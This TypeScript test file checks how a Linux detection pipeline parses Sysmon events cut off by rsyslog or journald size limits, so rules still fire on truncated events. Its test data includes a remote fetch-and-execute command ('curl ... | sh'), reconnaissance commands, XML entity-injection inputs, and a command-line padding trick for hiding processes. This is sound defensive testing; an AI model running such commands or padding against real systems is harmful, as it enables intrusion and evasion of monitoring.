/**
 * S15-R01: a Sysmon for Linux event that ends early.
 *
 * rsyslog cuts a message at its size limit, 8 KB by default (Sysmon's README: "defaults are
 * often between 1KB and 8KB"), and Centinela cuts a line at 65,536 characters. The session
 * rejected such an event whole (S15-03). A command line padded past the limit then made its
 * process invisible, and so did the long class path of an ordinary Java service: for the
 * JVM, and for every child that carries that command line as `ParentCommandLine`.
 *
 * The event is now read up to the cut and marked (`log.flags: truncated`), so the rules
 * see what came before the cut. What the reader refuses is still refused before the cut,
 * and an event cut before `System` ends is still rejected: it cannot be told what it is.
 */
import { join } from 'node:path';
import type { NormalizedEvent } from '@centinela/shared';
import { describe, expect, it } from 'vitest';
import { createDetector, loadRuleSet } from '../../src/detection/index.js';
import { MAX_LINE_LENGTH } from '../../src/parsers/common.js';
import { journaldParser, MAX_JOURNAL_ENTRY_LENGTH } from '../../src/parsers/journald.js';
import { sysmonLinuxParser } from '../../src/parsers/sysmon-linux/index.js';
import { readSysmonXml, type SysmonXmlEvent } from '../../src/parsers/sysmon-linux/xml.js';
import { repoRoot } from '../../src/paths.js';
import type { IngestContext, Parser } from '../../src/pipeline/types.js';
import {
  JAVA_CHILD_RESOLVED,
  processCreate,
  syslogLine,
  sysmonJournalEntry,
  sysmonXml,
} from './sysmon-linux-samples.js';

const BOUND_MS = 250;
/** rsyslog's default `maxMessageSize` is 8k; the header takes a part of it. */
const RSYSLOG_CUT = 8_096;

const ctx: IngestContext = {
  source: 'sysmon_linux',
  host: 'unknown',
  receivedAt: new Date('2026-10-21T19:10:00Z'),
  timezone: 'UTC',
};

function read(text: string): SysmonXmlEvent {
  const result = readSysmonXml(text);
  if (!result.ok) throw new Error(`rejected: ${result.reason}`);
  return result.event;
}

function rejection(text: string): string {
  const result = readSysmonXml(text);
  if (result.ok) throw new Error('accepted');
  return result.reason;
}

function parse(parser: Parser, line: string) {
  const result = parser.parse(line, { ...ctx, source: parser.source });
  if (!result.ok) throw new Error(`rejected: ${result.reason}`);
  return result.event;
}

/** The text up to and including the first occurrence of `marker`. */
function upTo(text: string, marker: string): string {
  const at = text.indexOf(marker);
  if (at === -1) throw new Error(`no ${marker} in the sample`);
  return text.slice(0, at + marker.length);
}

const PROCESS = processCreate({
  Image: '/usr/bin/bash',
  CommandLine: 'bash -c "id & whoami"',
  User: 'svc01',
});
const xml = sysmonXml(1, PROCESS);
const names = (event: SysmonXmlEvent) => event.data.map(([name]) => name);
const value = (event: SysmonXmlEvent, name: string) =>
  event.data.find(([key]) => key === name)?.[1];

describe('readSysmonXml: an event that ends early (S15-R01)', () => {
  it('reads a whole event as not cut', () => {
    const event = read(xml);
    expect(event.cut).toBe(false);
    expect(value(event, 'CommandLine')).toBe('bash -c "id & whoami"');
  });

  it('keeps what came before a cut in a value, the value in part', () => {
    const event = read(upTo(xml, '<Data Name="CommandLine">bash -c &quot;id'));
    expect(event.cut).toBe(true);
    expect(event.eventId).toBe(1);
    expect(event.computer).toBe('host01');
    expect(value(event, 'Image')).toBe('/usr/bin/bash');
    expect(value(event, 'CommandLine')).toBe('bash -c "id');
    expect(names(event).at(-1)).toBe('CommandLine');
    expect(names(event)).not.toContain('User');
  });

  it('leaves out a reference the cut fell in', () => {
    for (const tail of ['&', '&am', '&amp', '&#x2', '&#']) {
      const event = read(`${upTo(xml, '<Data Name="CommandLine">bash -c &quot;id ')}${tail}`);
      expect(event.cut, tail).toBe(true);
      expect(value(event, 'CommandLine'), tail).toBe('bash -c "id ');
    }
  });

  it('leaves out an element whose start tag the cut fell in', () => {
    const before = upTo(xml, '<Data Name="Image">/usr/bin/bash</Data>');
    for (const tail of [
      '<',
      '<Da',
      '<Data',
      '<Data ',
      '<Data Name',
      '<Data Name="Comm',
      '<Data Name="CommandLine"',
    ]) {
      const event = read(`${before}${tail}`);
      expect(event.cut, tail).toBe(true);
      expect(names(event).at(-1), tail).toBe('Image');
      expect(value(event, 'Image'), tail).toBe('/usr/bin/bash');
    }
  });

  it('keeps the whole value when the cut fell in its end tag', () => {
    const before = upTo(xml, '<Data Name="Image">/usr/bin/bash');
    for (const tail of ['<', '</', '</Da', '</Data']) {
      const event = read(`${before}${tail}`);
      expect(event.cut, tail).toBe(true);
      expect(value(event, 'Image'), tail).toBe('/usr/bin/bash');
    }
  });

  it('reads an event that lost only its last end tags, and one cut right after System', () => {
    const whole = read(xml);
    for (const lost of ['>', 'Event>', '</Event>', 'Data></Event>', '</EventData></Event>']) {
      const event = read(xml.slice(0, -lost.length));
      expect(event.cut, lost).toBe(true);
      expect(event.data, lost).toEqual(whole.data);
    }
    for (const tail of ['', '<', '<EventDa', '<EventData', '<EventData>']) {
      const event = read(`${upTo(xml, '</System>')}${tail}`);
      expect(event.cut, tail).toBe(true);
      expect(event.data, tail).toEqual([]);
    }
  });

  it.each([
    ['at the start', '<'],
    ['in the root element', '<Eve'],
    ['in an element name of System', '<Event><Sys'],
    ['in an attribute of System', '<Event><System><Provider Name="Linux-Sysm'],
    ['in the text of Computer', upTo(xml, '<Computer>hos')],
    ['in the end tag of System', upTo(xml, '</System>').slice(0, -1)],
  ])('still rejects an event cut before System ends: %s', (_label, text) => {
    expect(rejection(text)).toBe('invalid Sysmon XML: unterminated');
  });

  it.each([
    ['a DOCTYPE', `<!DOCTYPE x [<!ENTITY a "b">]>${xml.slice(0, 700)}`, 'DOCTYPE not allowed'],
    ['an entity', `${upTo(xml, '<Data Name="CommandLine">')}&xxe; and`, 'entity not allowed'],
    ['a fourth level', `${upTo(xml, '<Data Name="CommandLine">')}<b>x`, 'too deeply nested'],
    ['a comment', `${upTo(xml, '<Data Name="CommandLine">')}<!-- x`, 'comment not allowed'],
    ['a CDATA section', `${upTo(xml, '<Data Name="CommandLine">')}<![CDATA[x`, 'CDATA not allowed'],
    [
      'an element EventData does not have',
      `${upTo(xml, '<EventData>')}<Script>x`,
      'unexpected element',
    ],
    [
      'a reference to NUL',
      `${upTo(xml, '<Data Name="CommandLine">')}&#0; and`,
      'character reference',
    ],
    [
      'an invalid EventID',
      '<Event><System><EventID>x</EventID></System><EventData><Data Name="Image">/b',
      'invalid EventID',
    ],
    [
      'no EventID',
      '<Event><System><Computer>h</Computer></System><EventData><Data Name="Image">/b',
      'missing EventID',
    ],
  ])('still rejects, before a cut, %s', (_label, text, reason) => {
    expect(rejection(text)).toContain(reason);
  });

  it('reads the longest cut value in linear time', () => {
    const text = `${upTo(xml, '<Data Name="CommandLine">')}${'&amp;&lt;&#65;x'.repeat(4_000)}`;
    expect(text.length).toBeLessThanOrEqual(MAX_LINE_LENGTH);
    const started = performance.now();
    const event = read(text);
    expect(performance.now() - started).toBeLessThan(BOUND_MS);
    expect(event.cut).toBe(true);
    expect(value(event, 'CommandLine')).toBe('&<Ax'.repeat(4_000));
  });
});

describe('sysmon_linux: an event rsyslog cut (S15-R01)', () => {
  const padded = processCreate({
    Image: '/usr/bin/curl',
    CommandLine: `curl -s http://198.51.100.7/x.sh ${'A'.repeat(9_000)}`,
    User: 'svc01',
  });

  it('reads a process whose command line was padded past the message size, up to the cut', () => {
    const line = syslogLine(sysmonXml(1, padded)).slice(0, RSYSLOG_CUT);
    // This line was rejected whole: 'invalid Sysmon XML: unterminated'.
    const event = parse(sysmonLinuxParser, line);
    expect(event).toMatchObject({ action: 'process_start', category: 'process', host: 'host01' });
    expect(event.fields).toMatchObject({ Image: '/usr/bin/curl', 'log.flags': 'truncated' });
    expect(String(event.fields.CommandLine)).toMatch(
      /^curl -s http:\/\/198\.51\.100\.7\/x\.sh A+$/,
    );
    // What Sysmon writes after the command line did not arrive.
    expect(event.fields).not.toHaveProperty(['User']);
    expect(event.fields).not.toHaveProperty(['ParentImage']);
    expect(event.user).toBeUndefined();
  });

  it('reads the child of a JVM with a long class path, cut in its parent command line', () => {
    const child = processCreate({
      ...Object.fromEntries(JAVA_CHILD_RESOLVED),
      ParentCommandLine: `/usr/bin/java -cp ${'/opt/app/lib/dependency-1.0.jar:'.repeat(300)} Main`,
    });
    const line = syslogLine(sysmonXml(1, child)).slice(0, RSYSLOG_CUT);
    const event = parse(sysmonLinuxParser, line);
    expect(event.fields).toMatchObject({
      Image: '/usr/bin/dash',
      CommandLine: '/bin/sh -c id',
      User: 'svc01',
      ParentImage: '/usr/lib/jvm/java-17-openjdk-amd64/bin/java',
      'log.flags': 'truncated',
    });
    expect(String(event.fields.ParentCommandLine)).toMatch(/^\/usr\/bin\/java -cp \/opt\/app/);
    expect(event.user).toBe('svc01');
  });

  it('does not mark an event that arrived whole', () => {
    const event = parse(sysmonLinuxParser, syslogLine(sysmonXml(1, PROCESS)));
    expect(event.fields).not.toHaveProperty(['log.flags']);
  });

  it('reads a line longer than the parsers read up to that length, in bounded time', () => {
    const huge = syslogLine(sysmonXml(1, processCreate({ CommandLine: 'a'.repeat(1_000_000) })));
    expect(huge.length).toBeGreaterThan(MAX_LINE_LENGTH);
    const started = performance.now();
    // This line was rejected: 'line too long'.
    const event = parse(sysmonLinuxParser, huge);
    expect(performance.now() - started).toBeLessThan(BOUND_MS);
    expect(event.fields).toMatchObject({ Image: '/usr/bin/bash', 'log.flags': 'truncated' });
    expect(event.fields.CommandLine).toBe('a'.repeat(8_192));
    expect(event.message).toHaveLength(8_192);
  });

  it('still rejects a cut line whose event it cannot name', () => {
    const result = sysmonLinuxParser.parse(syslogLine(sysmonXml(1, PROCESS)).slice(0, 120), ctx);
    expect(result).toEqual({ ok: false, reason: 'invalid Sysmon XML: unterminated' });
  });
});

describe('journald: a Sysmon event that ends early (S15-R01)', () => {
  it('reads Sysmon XML that was cut before it reached the journal, up to the cut', () => {
    const cut = upTo(xml, '<Data Name="CommandLine">bash -c &quot;id');
    const event = parse(journaldParser, sysmonJournalEntry(cut));
    expect(event).toMatchObject({ source: 'journald', action: 'process_start' });
    expect(event.fields).toMatchObject({
      Image: '/usr/bin/bash',
      CommandLine: 'bash -c "id',
      'log.flags': 'truncated',
    });
  });

  it('reads an entry longer than a line, with its event cut at the length of a line', () => {
    const big = sysmonXml(
      1,
      processCreate({ Image: '/usr/bin/curl', CommandLine: `curl ${'A'.repeat(150_000)}` }),
    );
    const entry = sysmonJournalEntry(big);
    expect(entry.length).toBeGreaterThan(MAX_LINE_LENGTH);
    expect(entry.length).toBeLessThan(MAX_JOURNAL_ENTRY_LENGTH);
    const started = performance.now();
    // This entry was rejected: 'line too long'.
    const event = parse(journaldParser, entry);
    expect(performance.now() - started).toBeLessThan(BOUND_MS);
    expect(event.fields).toMatchObject({ Image: '/usr/bin/curl', 'log.flags': 'truncated' });
    expect(String(event.fields.CommandLine)).toHaveLength(8_192);
  });

  it('reads the same entry when journald holds the message as bytes', () => {
    const big = sysmonXml(
      1,
      processCreate({ Image: '/usr/bin/curl', CommandLine: `curl ${'A'.repeat(150_000)}` }),
    );
    const entry = sysmonJournalEntry(big, { MESSAGE: [...Buffer.from(big, 'utf8')] });
    expect(entry.length).toBeGreaterThan(4 * MAX_LINE_LENGTH);
    expect(entry.length).toBeLessThan(MAX_JOURNAL_ENTRY_LENGTH);
    const started = performance.now();
    const event = parse(journaldParser, entry);
    expect(performance.now() - started).toBeLessThan(BOUND_MS);
    expect(event.fields).toMatchObject({ Image: '/usr/bin/curl', 'log.flags': 'truncated' });
  });

  it('rejects an entry longer than a syslog datagram can make it, before reading it', () => {
    const entry = sysmonJournalEntry('a'.repeat(MAX_JOURNAL_ENTRY_LENGTH));
    const started = performance.now();
    const result = journaldParser.parse(entry, { ...ctx, source: 'journald' });
    expect(performance.now() - started).toBeLessThan(BOUND_MS);
    expect(result).toEqual({ ok: false, reason: 'line too long' });
  });
});

describe('the rules on a cut event (S15-R01)', () => {
  const rulesDir = join(repoRoot, 'rules');
  const ruleNames = new Map(
    loadRuleSet(rulesDir).rules.map(({ meta }) => [meta.id, meta.path.split('/').pop() ?? meta.id]),
  );

  function rulesFor(line: string): string[] {
    const event: NormalizedEvent = {
      ...parse(sysmonLinuxParser, line),
      id: '01930f6e-8a4b-7c2d-9e1f-000000000001',
      ingestedAt: ctx.receivedAt.toISOString(),
    };
    return createDetector({ rulesDir })
      .process(event)
      .map((candidate) => ruleNames.get(candidate.rule.id) ?? candidate.rule.id)
      .sort();
  }

  it('raises the rule for a shell started by Java when the JVM has a long class path', () => {
    const child = (parentCommandLine: string) =>
      syslogLine(
        sysmonXml(
          1,
          processCreate({
            ...Object.fromEntries(JAVA_CHILD_RESOLVED),
            Image: '/usr/bin/bash',
            CommandLine: 'bash -c "curl -s http://198.51.100.7/x.sh | sh"',
            ParentCommandLine: parentCommandLine,
          }),
        ),
      );
    const short = rulesFor(child('/usr/bin/java -jar /opt/app/app.jar'));
    expect(short).toContain('proc_creation_lnx_susp_java_children.yml');
    const long = child(`/usr/bin/java -cp ${'/opt/app/lib/dependency-1.0.jar:'.repeat(300)} Main`);
    expect(long.length).toBeGreaterThan(RSYSLOG_CUT);
    // The cut event raised nothing: it was rejected.
    expect(rulesFor(long.slice(0, RSYSLOG_CUT))).toEqual(short);
  });
});
